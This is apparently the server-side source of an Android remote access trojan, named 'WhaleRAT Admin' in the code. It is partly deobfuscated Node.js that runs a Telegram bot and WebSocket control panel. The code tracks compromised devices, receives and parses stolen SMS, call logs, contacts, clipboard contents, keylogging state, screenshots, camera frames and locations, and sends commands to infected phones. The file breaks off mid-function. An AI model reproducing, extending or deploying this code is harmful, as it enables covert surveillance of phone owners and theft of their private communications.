const express = require("express");
const webSocket = require("ws");
const http = require("http");
const telegramBot = require("node-telegram-bot-api");
const multer = require("multer");
const bodyParser = require("body-parser");
const path = require("path");
const fs = require("fs");
const session = require("express-session");
const crypto = require("crypto");
const cfg = JSON.parse(
  fs.readFileSync(path.join(__dirname, "config.json"), "utf8"),
);
const TOKEN = cfg.BOT_TOKEN;
const ADMIN_IDS = String(cfg.ADMIN_ID)
  .split(",")
  .map((_0x3945ed) => _0x3945ed.trim());
const BANNER_IMAGE = "https://iili.io/nDdZLnS.webp";
const PORT = cfg.PORT;
const ADMIN_CODE = cfg.ADMIN_CODE;
const ADMIN_USERNAME = cfg.ADMIN_USERNAME;
const STATE_PATH = path.join(__dirname, "state.json");
function loadAdminConfig() {
  try {
    const _0x39b667 = fs.readFileSync(STATE_PATH, "utf8");
    return JSON.parse(_0x39b667);
  } catch {
    return {};
  }
}
function saveAdminConfig() {
  try {
    fs.writeFileSync(STATE_PATH, JSON.stringify(adminConfig, null, 2));
  } catch (_0x115804) {}
}
let adminConfig = loadAdminConfig();
let autoGrabDCIM = false;
let autoScreenshotOnConnect = false;
function getDeviceMeta(_0x1de667) {
  if (!adminConfig.deviceMeta) {
    adminConfig.deviceMeta = {};
  }
  if (!adminConfig.deviceMeta[_0x1de667]) {
    adminConfig.deviceMeta[_0x1de667] = {};
  }
  return adminConfig.deviceMeta[_0x1de667];
}
function setDeviceMeta(_0x3d78c6, _0x44f1c7, _0x3517f9) {
  const _0x319256 = getDeviceMeta(_0x3d78c6);
  _0x319256[_0x44f1c7] = _0x3517f9;
  saveAdminConfig();
}
const app = express();
app.set("trust proxy", 1);
const server = http.createServer(app);
const wss = new webSocket.Server({
  server: server,
  perMessageDeflate: false,
});
const bot = new telegramBot(TOKEN, {
  polling: true,
});
const DEV_WATERMARK =
  '\n\n👨‍💻 <b>Developer:</b> <a href="https://github.com/zidhuxdev">ZidhuXD</a>';
const _origSendMessage = bot.sendMessage.bind(bot);
bot.sendMessage = function (_0x232467, _0x206ccb, _0x35af9b = {}) {
  if (_0x35af9b.parse_mode === "HTML" || !_0x35af9b.parse_mode) {
    _0x35af9b.parse_mode = "HTML";
    _0x206ccb += DEV_WATERMARK;
  }
  _0x35af9b.disable_web_page_preview =
    _0x35af9b.disable_web_page_preview || true;
  return _origSendMessage(_0x232467, _0x206ccb, _0x35af9b);
};
const _origSendPhoto = bot.sendPhoto.bind(bot);
bot.sendPhoto = function (_0x14a5b6, _0x135bbb, _0x40250d = {}) {
  if (_0x40250d.caption) {
    _0x40250d.parse_mode = _0x40250d.parse_mode || "HTML";
    _0x40250d.caption += DEV_WATERMARK;
  }
  return _origSendPhoto(_0x14a5b6, _0x135bbb, _0x40250d);
};
const _origSendDocument = bot.sendDocument.bind(bot);
bot.sendDocument = function (_0x4df9c3, _0x239007, _0xf62bd = {}) {
  if (_0xf62bd.caption) {
    _0xf62bd.parse_mode = _0xf62bd.parse_mode || "HTML";
    _0xf62bd.caption += DEV_WATERMARK;
  }
  return _origSendDocument(_0x4df9c3, _0x239007, _0xf62bd);
};
app.use(
  session({
    secret: crypto.randomBytes(32).toString("hex"),
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: false,
      httpOnly: true,
      sameSite: "strict",
      maxAge: 300000,
    },
  }),
);
const devices = new Map();
const deviceMemory = new Map();
const LOG_FILE_PATH = path.join(__dirname, "logs.jsonl");
const LOG_RETENTION_MS = 172800000;
const LOG_DEDUP_WINDOW_MS = 2000;
const logStore = new Map();
(function loadLogsFromDisk() {
  try {
    if (fs.existsSync(LOG_FILE_PATH)) {
      const _0x27d1a0 = Date.now() - LOG_RETENTION_MS;
      const _0x550b04 = fs.readFileSync(LOG_FILE_PATH, "utf8");
      const _0x17a2f7 = _0x550b04
        .split("\n")
        .filter((_0x49f8aa) => _0x49f8aa.trim());
      let _0x23a01d = 0;
      let _0x4602c8 = 0;
      for (const _0x55da4f of _0x17a2f7) {
        try {
          const _0x368085 = JSON.parse(_0x55da4f);
          if (_0x368085.ts < _0x27d1a0) {
            _0x4602c8++;
            continue;
          }
          if (!logStore.has(_0x368085.uuid)) {
            logStore.set(_0x368085.uuid, []);
          }
          logStore.get(_0x368085.uuid).push({
            message: _0x368085.msg,
            file_url: _0x368085.fileUrl || null,
            ts: _0x368085.ts,
          });
          _0x23a01d++;
        } catch {}
      }
      console.log(
        "[LOG DB] Loaded " +
          _0x23a01d +
          " logs from disk (" +
          _0x4602c8 +
          " expired entries skipped)",
      );
      if (_0x4602c8 > 100) {
        compactLogFile();
      }
    }
  } catch (_0x24d61c) {
    console.error("[LOG DB] Failed to load logs:", _0x24d61c.message);
  }
})();
function appendLogToDisk(_0x35f5ab, _0x18be23, _0x1a9026, _0x56d18a) {
  try {
    const _0x4865ea =
      JSON.stringify({
        uuid: _0x35f5ab,
        msg: _0x18be23,
        fileUrl: _0x1a9026 || undefined,
        ts: _0x56d18a,
      }) + "\n";
    fs.appendFileSync(LOG_FILE_PATH, _0x4865ea);
  } catch (_0x23c7d0) {
    console.error("[LOG DB] Append error:", _0x23c7d0.message);
  }
}
function compactLogFile() {
  try {
    const _0x4df876 = Date.now() - LOG_RETENTION_MS;
    const _0x412a15 = [];
    logStore.forEach((_0x4eda7c, _0x11e0f3) => {
      const _0x503290 = _0x4eda7c.filter(
        (_0x1e19fd) => _0x1e19fd.ts >= _0x4df876,
      );
      logStore.set(_0x11e0f3, _0x503290);
      _0x503290.forEach((_0x4a431c) => {
        _0x412a15.push(
          JSON.stringify({
            uuid: _0x11e0f3,
            msg: _0x4a431c.message,
            fileUrl: _0x4a431c.file_url || undefined,
            ts: _0x4a431c.ts,
          }),
        );
      });
    });
    fs.writeFileSync(
      LOG_FILE_PATH,
      _0x412a15.join("\n") + (_0x412a15.length ? "\n" : ""),
    );
    console.log(
      "[LOG DB] Compacted log file: " + _0x412a15.length + " entries kept",
    );
  } catch (_0x3e9941) {
    console.error("[LOG DB] Compact error:", _0x3e9941.message);
  }
}
function deviceLog(_0x2e9938, _0x59ff86, _0x359bfb = {}) {
  if (!_0x2e9938 || !_0x59ff86) {
    return false;
  }
  const _0x4173df = Date.now();
  const _0x5f4da3 = devices.get(_0x2e9938);
  if (!_0x359bfb.skipDedup) {
    const _0x4e519e = logStore.get(_0x2e9938);
    if (_0x4e519e && _0x4e519e.length > 0) {
      const _0x474cfd = _0x4e519e[_0x4e519e.length - 1];
      if (
        _0x474cfd.message === _0x59ff86 &&
        _0x4173df - _0x474cfd.ts < LOG_DEDUP_WINDOW_MS
      ) {
        return false;
      }
    }
  }
  const _0x207120 = {
    message: _0x59ff86,
    file_url: _0x359bfb.fileUrl || null,
    ts: _0x4173df,
  };
  if (!logStore.has(_0x2e9938)) {
    logStore.set(_0x2e9938, []);
  }
  logStore.get(_0x2e9938).push(_0x207120);
  appendLogToDisk(_0x2e9938, _0x59ff86, _0x359bfb.fileUrl, _0x4173df);
  if (_0x5f4da3) {
    _0x5f4da3.logs.push(_0x59ff86);
    if (_0x5f4da3.logs.length > 500) {
      _0x5f4da3.logs.shift();
    }
    const _0x5d5cf8 = {
      log: _0x59ff86,
      logs: _0x5f4da3.logs,
      ...(_0x359bfb.extraPayload || {}),
    };
    if (_0x359bfb.fileUrl) {
      _0x5d5cf8.fileUrl = _0x359bfb.fileUrl;
    }
    broadcastPanelEvent(_0x2e9938, "log_update", _0x5d5cf8);
  }
  return true;
}
function getDeviceLogs(_0x3238e1) {
  const _0x5aaaf6 = Date.now() - LOG_RETENTION_MS;
  const _0x3735d7 = logStore.get(_0x3238e1) || [];
  return _0x3735d7.filter((_0x5c69ed) => _0x5c69ed.ts >= _0x5aaaf6);
}
function clearDeviceLogs(_0x318acd) {
  logStore.delete(_0x318acd);
}
function clearAllLogs() {
  logStore.clear();
  try {
    fs.writeFileSync(LOG_FILE_PATH, "");
  } catch {}
}
setInterval(() => {
  const _0x163253 = Date.now() - LOG_RETENTION_MS;
  let _0x49e174 = 0;
  logStore.forEach((_0x309c3b, _0x101bff) => {
    const _0x1a978e = _0x309c3b.length;
    const _0x1aabbb = _0x309c3b.filter(
      (_0x56109b) => _0x56109b.ts >= _0x163253,
    );
    logStore.set(_0x101bff, _0x1aabbb);
    _0x49e174 += _0x1a978e - _0x1aabbb.length;
  });
  if (_0x49e174 > 0) {
    console.log("[LOG DB] Purged " + _0x49e174 + " logs older than 2 days");
    compactLogFile();
  }
}, 3600000);
console.log("[LOG DB] JSONL log store initialized at " + LOG_FILE_PATH);
function updateDevice(_0x3f4970, _0x4d6a4f) {
  if (!_0x3f4970) {
    return null;
  }
  let _0x21bb87 = devices.get(_0x3f4970);
  if (!_0x21bb87) {
    const _0x484c2e = deviceMemory.get(_0x3f4970) || {};
    const _0x44ee0f = getDeviceMeta(_0x3f4970);
    _0x21bb87 = {
      uuid: _0x3f4970,
      logs: [],
      galleryImages: [],
      screenshotGallery: [],
      audioFiles: [],
      screenRecordGallery: [],
      lastFiles: null,
      latestScreenshot: null,
      latestLocation: null,
      latestFileUrl: null,
      latestCameraFrame: null,
      latestScreenFrame: null,
      lastSmsText: null,
      smsList: [],
      lastCallsText: null,
      callsList: [],
      lastContactsText: null,
      contactsList: [],
      clipboardData: [],
      appsList: [],
      deviceInfoList: [],
      lastSeen: Date.now(),
      status: "Offline",
      model: _0x484c2e.model || null,
      battery: _0x484c2e.battery || null,
      keylogEnabled: _0x484c2e.keylogEnabled || false,
      nickname: _0x44ee0f.nickname || null,
      tags: _0x44ee0f.tags || [],
    };
    devices.set(_0x3f4970, _0x21bb87);
  }
  if (
    _0x4d6a4f.model &&
    _0x4d6a4f.model !== "Unknown" &&
    _0x4d6a4f.model !== "Unknown Device"
  ) {
    _0x21bb87.model = _0x4d6a4f.model;
  } else if (!_0x21bb87.model && _0x4d6a4f.model) {
    _0x21bb87.model = _0x4d6a4f.model;
  }
  delete _0x4d6a4f.model;
  Object.assign(_0x21bb87, _0x4d6a4f);
  _0x21bb87.lastSeen = Date.now();
  const _0x2ff3e3 = deviceMemory.get(_0x3f4970) || {};
  if (
    _0x21bb87.model &&
    _0x21bb87.model !== "Unknown" &&
    _0x21bb87.model !== "Unknown Device"
  ) {
    _0x2ff3e3.model = _0x21bb87.model;
  }
  if (_0x21bb87.battery !== undefined && _0x21bb87.battery !== null) {
    _0x2ff3e3.battery = _0x21bb87.battery;
  }
  if (_0x21bb87.keylogEnabled !== undefined) {
    _0x2ff3e3.keylogEnabled = _0x21bb87.keylogEnabled;
  }
  deviceMemory.set(_0x3f4970, _0x2ff3e3);
  return _0x21bb87;
}
function parseCallsContent(_0x4a7de1) {
  if (!_0x4a7de1) {
    return [];
  }
  const _0x4096a8 = _0x4a7de1.split(/\n\s*\n/);
  const _0x4447d0 = [];
  _0x4096a8.forEach((_0x2f36b9) => {
    if (!_0x2f36b9.trim() || _0x2f36b9.includes("Call log :")) {
      return;
    }
    const _0x53c2b1 = _0x2f36b9.split("\n");
    let _0x42153f = {
      name: "",
      number: "",
      duration: "",
      type: "Unknown",
      date: "",
    };
    _0x53c2b1.forEach((_0x38fa99) => {
      const _0xb2d3d7 = _0x38fa99.trim();
      if (_0xb2d3d7.startsWith("Name:")) {
        _0x42153f.name = _0xb2d3d7.replace("Name:", "").trim();
      } else if (_0xb2d3d7.startsWith("Number:")) {
        _0x42153f.number = _0xb2d3d7.replace("Number:", "").trim();
      } else if (_0xb2d3d7.startsWith("Duration:")) {
        _0x42153f.duration = _0xb2d3d7.replace("Duration:", "").trim();
      } else if (_0xb2d3d7.startsWith("Type:")) {
        _0x42153f.type = _0xb2d3d7.replace("Type:", "").trim();
      } else if (_0xb2d3d7.startsWith("Date:")) {
        _0x42153f.date = _0xb2d3d7.replace("Date:", "").trim();
      }
    });
    if (_0x42153f.number || _0x42153f.name) {
      _0x4447d0.push(_0x42153f);
    }
  });
  return _0x4447d0;
}
function parseSmsContent(_0x18c44d) {
  if (!_0x18c44d) {
    return [];
  }
  const _0x4cb167 = _0x18c44d.split(/\n\s*\n/);
  const _0x67931d = [];
  _0x4cb167.forEach((_0x46d8ea) => {
    if (!_0x46d8ea.trim() || _0x46d8ea.trim().startsWith("All SMS:")) {
      return;
    }
    const _0x10854e = _0x46d8ea.split("\n");
    let _0x19f1e3 = {
      from: "",
      date: "",
      message: "",
      type: "INBOX",
    };
    let _0x51f161 = [];
    let _0x22b246 = false;
    _0x10854e.forEach((_0xf726b1) => {
      const _0x363dc0 = _0xf726b1.trim();
      if (_0x363dc0.startsWith("From:")) {
        _0x19f1e3.from = _0x363dc0.replace("From:", "").trim();
        _0x22b246 = false;
      } else if (_0x363dc0.startsWith("Date:")) {
        _0x19f1e3.date = _0x363dc0.replace("Date:", "").trim();
        _0x22b246 = false;
      } else if (_0x363dc0.startsWith("Message:")) {
        _0x51f161.push(_0x363dc0.replace("Message:", "").trim());
        _0x22b246 = true;
      } else if (_0x22b246) {
        _0x51f161.push(_0x363dc0);
      }
    });
    _0x19f1e3.message = _0x51f161.join("\n");
    if (_0x19f1e3.from || _0x19f1e3.message) {
      _0x67931d.push(_0x19f1e3);
    }
  });
  return _0x67931d;
}
function parseContactsContent(_0x5bd160) {
  if (!_0x5bd160) {
    return [];
  }
  const _0x23cb3c = _0x5bd160.split(/\n\s*\n/);
  const _0x32e827 = [];
  const _0x4af954 = new Set();
  _0x23cb3c.forEach((_0x32a9f7) => {
    if (
      !_0x32a9f7.trim() ||
      _0x32a9f7.trim().startsWith("Contacts:") ||
      _0x32a9f7.trim().startsWith("All Contacts:")
    ) {
      return;
    }
    const _0x31dfd2 = _0x32a9f7.split("\n");
    let _0x59d6d6 = {
      name: "",
      number: "",
    };
    _0x31dfd2.forEach((_0x559961) => {
      const _0x296c2a = _0x559961.trim();
      if (_0x296c2a.startsWith("Name:")) {
        _0x59d6d6.name = _0x296c2a.replace("Name:", "").trim();
      } else if (_0x296c2a.startsWith("Number:")) {
        _0x59d6d6.number = _0x296c2a.replace("Number:", "").trim();
      } else if (_0x296c2a.startsWith("Phone:")) {
        _0x59d6d6.number = _0x296c2a.replace("Phone:", "").trim();
      } else if (_0x296c2a.startsWith("Mobile:")) {
        _0x59d6d6.number = _0x296c2a.replace("Mobile:", "").trim();
      } else if (
        !_0x59d6d6.name &&
        _0x296c2a.length > 0 &&
        !_0x296c2a.includes(":")
      ) {
        _0x59d6d6.name = _0x296c2a;
      } else if (!_0x59d6d6.number && /^[0-9+\-\s()]+$/.test(_0x296c2a)) {
        _0x59d6d6.number = _0x296c2a;
      }
    });
    if (_0x59d6d6.name || _0x59d6d6.number) {
      const _0x5784bf = (_0x59d6d6.name || "").trim().toLowerCase();
      const _0x103e5b = (_0x59d6d6.number || "").replace(/[^0-9]/g, "");
      const _0xb00dba = _0x103e5b ? _0x5784bf + "|" + _0x103e5b : _0x5784bf;
      if (_0xb00dba && !_0x4af954.has(_0xb00dba)) {
        _0x4af954.add(_0xb00dba);
        _0x32e827.push(_0x59d6d6);
      }
    }
  });
  return _0x32e827;
}
function parseSingleNewSms(_0x134d31) {
  const _0x3877b6 = _0x134d31.split("\n");
  let _0xffdaaf = {
    from: "Unknown",
    date: new Date().toLocaleString(),
    message: "",
    type: "REALTIME",
  };
  let _0x30a214 = [];
  let _0x1cd6a3 = false;
  _0x3877b6.forEach((_0x2390df) => {
    const _0x56c06a = _0x2390df.trim();
    if (_0x56c06a.startsWith("From :") || _0x56c06a.startsWith("From:")) {
      _0xffdaaf.from = _0x56c06a.replace(/From\s*:/, "").trim();
    } else if (
      _0x56c06a.startsWith("Message :") ||
      _0x56c06a.startsWith("Message:")
    ) {
      _0x30a214.push(_0x56c06a.replace(/Message\s*:/, "").trim());
      _0x1cd6a3 = true;
    } else if (_0x1cd6a3) {
      _0x30a214.push(_0x56c06a);
    }
  });
  _0xffdaaf.message = _0x30a214.join("\n");
  return _0xffdaaf;
}
function broadcastPanelEvent(_0x1629a6, _0x2673c4, _0x385381) {
  if (!_0x1629a6) {
    return;
  }
  const _0x48dec8 = JSON.stringify({
    event: _0x2673c4,
    id: _0x1629a6,
    ..._0x385381,
    ts: Date.now(),
  });
  wss.clients.forEach((_0x144ff9) => {
    if (
      _0x144ff9.isPanel &&
      _0x144ff9.targetUuid === _0x1629a6 &&
      _0x144ff9.readyState === webSocket.OPEN
    ) {
      _0x144ff9.send(_0x48dec8);
    }
  });
}
function sendCommand(_0x3bd614, _0x202b26) {
  const _0x5887bd = devices.get(_0x3bd614);
  if (
    !_0x5887bd ||
    !_0x5887bd.ws ||
    _0x5887bd.ws.readyState !== webSocket.OPEN
  ) {
    return false;
  }
  _0x5887bd.ws.send(JSON.stringify(_0x202b26));
  return true;
}
const escapeHTML = (_0x43ba41) =>
  String(_0x43ba41).replace(
    /[&<>"']/g,
    (_0x8aa0ee) =>
      ({
        "&": "&amp;",
        "<": "&lt;",
        ">": "&gt;",
        '"': "&quot;",
        "'": "&#39;",
      })[_0x8aa0ee],
  );
const telegramState = new Map();
const activePanels = new Map();
const lastRequestBy = new Map();
app.use(
  bodyParser.json({
    limit: "200mb",
  }),
);
app.use(
  bodyParser.urlencoded({
    limit: "200mb",
    extended: true,
  }),
);
app.use(
  bodyParser.text({
    limit: "200mb",
    type: "text/*",
  }),
);
app.use(
  bodyParser.raw({
    limit: "200mb",
    type: "application/octet-stream",
  }),
);
const uploadDir = path.join(__dirname, "uploads");
if (!fs.existsSync(uploadDir)) {
  fs.mkdirSync(uploadDir, {
    recursive: true,
  });
}
app.use("/uploads", express.static(uploadDir));
app.get("/logo.png", (_0x232f1e, _0x1f216c) =>
  _0x1f216c.sendFile(path.join(__dirname, "public", "logo.png")),
);
const safeEqual = (_0x179fc4, _0x4df7b) => {
  const _0x365840 = crypto
    .createHash("sha256")
    .update(String(_0x179fc4))
    .digest();
  const _0x1b0a0b = crypto
    .createHash("sha256")
    .update(String(_0x4df7b))
    .digest();
  return crypto.timingSafeEqual(_0x365840, _0x1b0a0b);
};
const loginAttempts = new Map();
function requireAuth(_0x410f9d, _0x2ab7a7, _0x4c4b86) {
  if (_0x410f9d.session.authenticated) {
    return _0x4c4b86();
  }
  _0x2ab7a7.redirect("/login");
}
app.get("/login", (_0x2e1816, _0x1189a0) => {
  if (_0x2e1816.session.authenticated) {
    return _0x1189a0.redirect("/");
  }
  _0x1189a0.sendFile(path.join(__dirname, "public", "login.html"));
});
app.post("/login", (_0x167e77, _0x2fe8b1) => {
  const { username: _0x29d427, code: _0x57c044 } = _0x167e77.body;
  const _0x3b018c = _0x167e77.ip || _0x167e77.socket.remoteAddress;
  const _0xe44c2c = Date.now();
  const _0x5cc8b5 = loginAttempts.get(_0x3b018c) || {
    count: 0,
    until: 0,
  };
  if (_0xe44c2c < _0x5cc8b5.until) {
    const _0x44952b = Math.ceil((_0x5cc8b5.until - _0xe44c2c) / 1000);
    return _0x2fe8b1.redirect(
      "/login?error=" +
        encodeURIComponent(
          "Too many attempts. Try again in " + _0x44952b + "s.",
        ),
    );
  }
  const _0x30ed9c = _0x29d427 && safeEqual(_0x29d427, ADMIN_USERNAME);
  const _0x3b8b7a = _0x57c044 && safeEqual(_0x57c044, ADMIN_CODE);
  if (_0x30ed9c && _0x3b8b7a) {
    loginAttempts.delete(_0x3b018c);
    _0x167e77.session.regenerate((_0x4320da) => {
      if (_0x4320da) {
        return _0x2fe8b1.redirect(
          "/login?error=" + encodeURIComponent("Session error. Try again."),
        );
      }
      _0x167e77.session.authenticated = true;
      _0x167e77.session.loginTime = Date.now();
      _0x167e77.session.save(() => _0x2fe8b1.redirect("/"));
    });
    return;
  }
  _0x5cc8b5.count += 1;
  if (_0x5cc8b5.count >= 5) {
    _0x5cc8b5.until = _0xe44c2c + 60000;
    _0x5cc8b5.count = 0;
  }
  loginAttempts.set(_0x3b018c, _0x5cc8b5);
  _0x2fe8b1.redirect(
    "/login?error=" +
      encodeURIComponent("Invalid credentials. Please try again."),
  );
});
app.get("/logout", (_0x10edfa, _0x2541b6) => {
  _0x10edfa.session.destroy();
  _0x2541b6.redirect("/login");
});
app.get("/", requireAuth, (_0x349340, _0xc73f5e) =>
  _0xc73f5e.sendFile(path.join(__dirname, "public", "index.html")),
);
app.get("/files.html", requireAuth, (_0x24a558, _0x353efc) =>
  _0x353efc.sendFile(path.join(__dirname, "public", "files.html")),
);
app.get("/files", requireAuth, (_0x3d0ab8, _0x59ff3f) =>
  _0x59ff3f.sendFile(path.join(__dirname, "public", "files.html")),
);
app.get("/admin", requireAuth, (_0x5b492a, _0x2fd5b6) =>
  _0x2fd5b6.sendFile(path.join(__dirname, "public", "admin.html")),
);
app.get("/api/admin/stats", requireAuth, (_0x11a731, _0x4d4884) => {
  const _0x13e097 = new Set([...devices.keys(), ...deviceMemory.keys()]);
  const _0x5af565 = Array.from(_0x13e097).filter((_0x2ecce5) => {
    const _0x2aa1b5 = devices.get(_0x2ecce5);
    return (
      _0x2aa1b5 &&
      ((_0x2aa1b5.ws && _0x2aa1b5.ws.readyState === webSocket.OPEN) ||
        Date.now() - (_0x2aa1b5.lastSeen || 0) < 90000)
    );
  }).length;
  const _0x393c32 = process.memoryUsage();
  _0x4d4884.json({
    totalDevices: _0x13e097.size,
    onlineDevices: _0x5af565,
    uptimeSeconds: Math.floor(process.uptime()),
    memoryMB: Math.round(_0x393c32.rss / 1024 / 1024),
    heapUsedMB: Math.round(_0x393c32.heapUsed / 1024 / 1024),
    pid: process.pid,
    adminUsername: ADMIN_USERNAME,
  });
});
app.post("/api/admin/delete-device", requireAuth, (_0x168f38, _0x501927) => {
  const { uuid: _0x543d25 } = _0x168f38.body;
  if (!_0x543d25) {
    return _0x501927.status(400).json({
      error: "Missing uuid",
    });
  }
  const _0x313431 = devices.get(_0x543d25);
  if (_0x313431 && _0x313431.ws) {
    try {
      _0x313431.ws.terminate();
    } catch (_0x3c657e) {}
  }
  const _0x1e5310 = devices.delete(_0x543d25) | deviceMemory.delete(_0x543d25);
  activePanels.delete(_0x543d25);
  console.log("[ADMIN] Permanently deleted device: " + _0x543d25);
  _0x501927.json({
    success: true,
    deleted: !!_0x1e5310,
  });
});
app.post("/api/admin/clear-cache", requireAuth, (_0x4cf81e, _0x2d56be) => {
  const { uuid: _0x14a260 } = _0x4cf81e.body;
  const _0x2ecc27 = (_0x326de1) => {
    _0x326de1.logs = [];
    _0x326de1.galleryImages = [];
    _0x326de1.lastSmsText = null;
    _0x326de1.smsList = [];
    _0x326de1.lastCallsText = null;
    _0x326de1.callsList = [];
    _0x326de1.lastContactsText = null;
    _0x326de1.contactsList = [];
    _0x326de1.latestScreenshot = null;
    _0x326de1.latestCameraFrame = null;
    _0x326de1.latestScreenFrame = null;
    _0x326de1.latestFileUrl = null;
    _0x326de1.lastFiles = null;
  };
  if (_0x14a260) {
    const _0x1f7bcb = devices.get(_0x14a260);
    if (!_0x1f7bcb) {
      return _0x2d56be.status(404).json({
        error: "Device not found",
      });
    }
    _0x2ecc27(_0x1f7bcb);
    clearDeviceLogs(_0x14a260);
    console.log("[ADMIN] Cache cleared for device: " + _0x14a260);
    _0x2d56be.json({
      success: true,
      uuid: _0x14a260,
    });
  } else {
    devices.forEach((_0x3e4593) => _0x2ecc27(_0x3e4593));
    clearAllLogs();
    console.log("[ADMIN] Cache cleared for ALL devices");
    _0x2d56be.json({
      success: true,
      cleared: devices.size,
    });
  }
});
const {
  generateRegistrationOptions,
  verifyRegistrationResponse,
  generateAuthenticationOptions,
  verifyAuthenticationResponse,
} = require("@simplewebauthn/server");
const webauthnChallenges = new Map();
setInterval(() => {
  const _0x16dc7a = Date.now();
  webauthnChallenges.forEach((_0x440d56, _0x4d59e9) => {
    if (_0x440d56.expires < _0x16dc7a) {
      webauthnChallenges.delete(_0x4d59e9);
    }
  });
}, 300000);
function mkNonce() {
  return crypto.randomBytes(16).toString("hex");
}
const toB64 = (_0x28a87a) => Buffer.from(_0x28a87a).toString("base64url");
const fromB64 = (_0x3084d9) =>
  new Uint8Array(Buffer.from(_0x3084d9, "base64url"));
function getStoredCredentials() {
  return adminConfig.webauthnCredentials || [];
}
app.post(
  "/api/webauthn/register-options",
  requireAuth,
  async (_0x44e4bd, _0x451b11) => {
    try {
      const _0x4bd0e8 = getStoredCredentials().map((_0x54255d) => ({
        id: fromB64(_0x54255d.credentialID),
        type: "public-key",
        transports: _0x54255d.transports || ["internal"],
      }));
      const _0x37e343 = await generateRegistrationOptions({
        rpName: "WhaleRAT Admin",
        rpID: _0x44e4bd.hostname,
        userName: ADMIN_USERNAME,
        userDisplayName: "Admin",
        attestation: "none",
        authenticatorSelection: {
          authenticatorAttachment: "platform",
          userVerification: "required",
          residentKey: "discouraged",
        },
        excludeCredentials: _0x4bd0e8,
        timeout: 60000,
      });
      const _0x1d4274 = mkNonce();
      webauthnChallenges.set(_0x1d4274, {
        challenge: _0x37e343.challenge,
        expires: Date.now() + 300000,
        type: "reg",
        rpID: _0x44e4bd.hostname,
      });
      _0x451b11.json({
        ..._0x37e343,
        nonce: _0x1d4274,
      });
    } catch (_0x3f8cda) {
      console.error("[WEBAUTHN] register-options error:", _0x3f8cda.message);
      _0x451b11.status(500).json({
        error: _0x3f8cda.message,
      });
    }
  },
);
app.post(
  "/api/webauthn/register-verify",
  requireAuth,
  async (_0xa9e9dd, _0x303d4e) => {
    const { nonce: _0x1e74ca, ..._0x42a5ff } = _0xa9e9dd.body;
    if (!_0x1e74ca) {
      return _0x303d4e.status(400).json({
        error: "Missing nonce",
      });
    }
    const _0x3c6448 = webauthnChallenges.get(_0x1e74ca);
    if (
      !_0x3c6448 ||
      _0x3c6448.type !== "reg" ||
      _0x3c6448.expires < Date.now()
    ) {
      return _0x303d4e.status(400).json({
        error: "Invalid or expired challenge",
      });
    }
    webauthnChallenges.delete(_0x1e74ca);
    try {
      const _0x4ac21b =
        _0xa9e9dd.get("x-forwarded-proto") || _0xa9e9dd.protocol;
      const _0x4c1fcf = _0x4ac21b + "://" + _0xa9e9dd.get("host");
      const _0x5fd06c = await verifyRegistrationResponse({
        response: _0x42a5ff,
        expectedChallenge: _0x3c6448.challenge,
        expectedOrigin: _0x4c1fcf,
        expectedRPID: _0x3c6448.rpID,
        requireUserVerification: true,
      });
      if (!_0x5fd06c.verified || !_0x5fd06c.registrationInfo) {
        return _0x303d4e.status(400).json({
          error: "Verification failed",
        });
      }
      const {
        credentialID: _0x403f0a,
        credentialPublicKey: _0x2d03f1,
        counter: _0x1ef1a5,
        credentialDeviceType: _0x28fefa,
        credentialBackedUp: _0x16acf7,
      } = _0x5fd06c.registrationInfo;
      if (!adminConfig.webauthnCredentials) {
        adminConfig.webauthnCredentials = [];
      }
      const _0x1966f5 = toB64(_0x403f0a);
      if (
        !adminConfig.webauthnCredentials.find(
          (_0x4c45ce) => _0x4c45ce.credentialID === _0x1966f5,
        )
      ) {
        adminConfig.webauthnCredentials.push({
          credentialID: _0x1966f5,
          credentialPublicKey: toB64(_0x2d03f1),
          counter: _0x1ef1a5,
          transports: _0x42a5ff.response?.transports || ["internal"],
          deviceType: _0x28fefa,
          backedUp: _0x16acf7,
          registeredAt: new Date().toISOString(),
        });
        saveAdminConfig();
      }
      console.log(
        "[WEBAUTHN] Registered: ..." +
          _0x1966f5.slice(-8) +
          " (" +
          _0x28fefa +
          ")",
      );
      _0x303d4e.json({
        success: true,
      });
    } catch (_0x347313) {
      console.error("[WEBAUTHN] register-verify error:", _0x347313.message);
      _0x303d4e.status(400).json({
        error: _0x347313.message,
      });
    }
  },
);
app.post("/api/webauthn/remove", requireAuth, (_0x172ab9, _0x1f01d2) => {
  const { credentialID: _0x380cdc } = _0x172ab9.body;
  if (!_0x380cdc) {
    return _0x1f01d2.status(400).json({
      error: "Missing credentialID",
    });
  }
  const _0x59a846 = (adminConfig.webauthnCredentials || []).length;
  adminConfig.webauthnCredentials = (
    adminConfig.webauthnCredentials || []
  ).filter((_0x555da6) => _0x555da6.credentialID !== _0x380cdc);
  saveAdminConfig();
  const _0xf96d7d = _0x59a846 - adminConfig.webauthnCredentials.length;
  _0x1f01d2.json({
    success: true,
    removed: _0xf96d7d,
    remaining: adminConfig.webauthnCredentials.length,
  });
});
app.get("/api/webauthn/login-options", async (_0x46584e, _0x4f5a00) => {
  const _0x5a9e45 = getStoredCredentials();
  if (!_0x5a9e45.length) {
    return _0x4f5a00.json({
      available: false,
    });
  }
  try {
    const _0x1555ce = await generateAuthenticationOptions({
      rpID: _0x46584e.hostname,
      allowCredentials: _0x5a9e45.map((_0x4fc3e3) => ({
        id: fromB64(_0x4fc3e3.credentialID),
        type: "public-key",
        transports: _0x4fc3e3.transports || ["internal"],
      })),
      userVerification: "required",
      timeout: 60000,
    });
    const _0x38658e = mkNonce();
    webauthnChallenges.set(_0x38658e, {
      challenge: _0x1555ce.challenge,
      expires: Date.now() + 300000,
      type: "login",
      rpID: _0x46584e.hostname,
    });
    _0x4f5a00.json({
      available: true,
      ..._0x1555ce,
      nonce: _0x38658e,
    });
  } catch (_0x598965) {
    console.error("[WEBAUTHN] login-options error:", _0x598965.message);
    _0x4f5a00.status(500).json({
      error: _0x598965.message,
    });
  }
});
app.post("/api/webauthn/login-verify", async (_0x14cfae, _0x24a692) => {
  const { nonce: _0x3dd403, ..._0xc09526 } = _0x14cfae.body;
  if (!_0x3dd403) {
    return _0x24a692.status(400).json({
      error: "Missing nonce",
    });
  }
  const _0x3a5b03 = webauthnChallenges.get(_0x3dd403);
  if (
    !_0x3a5b03 ||
    _0x3a5b03.type !== "login" ||
    _0x3a5b03.expires < Date.now()
  ) {
    return _0x24a692.status(401).json({
      error: "Invalid or expired challenge",
    });
  }
  webauthnChallenges.delete(_0x3dd403);
  const _0x554518 = getStoredCredentials();
  const _0x174963 = _0x554518.find(
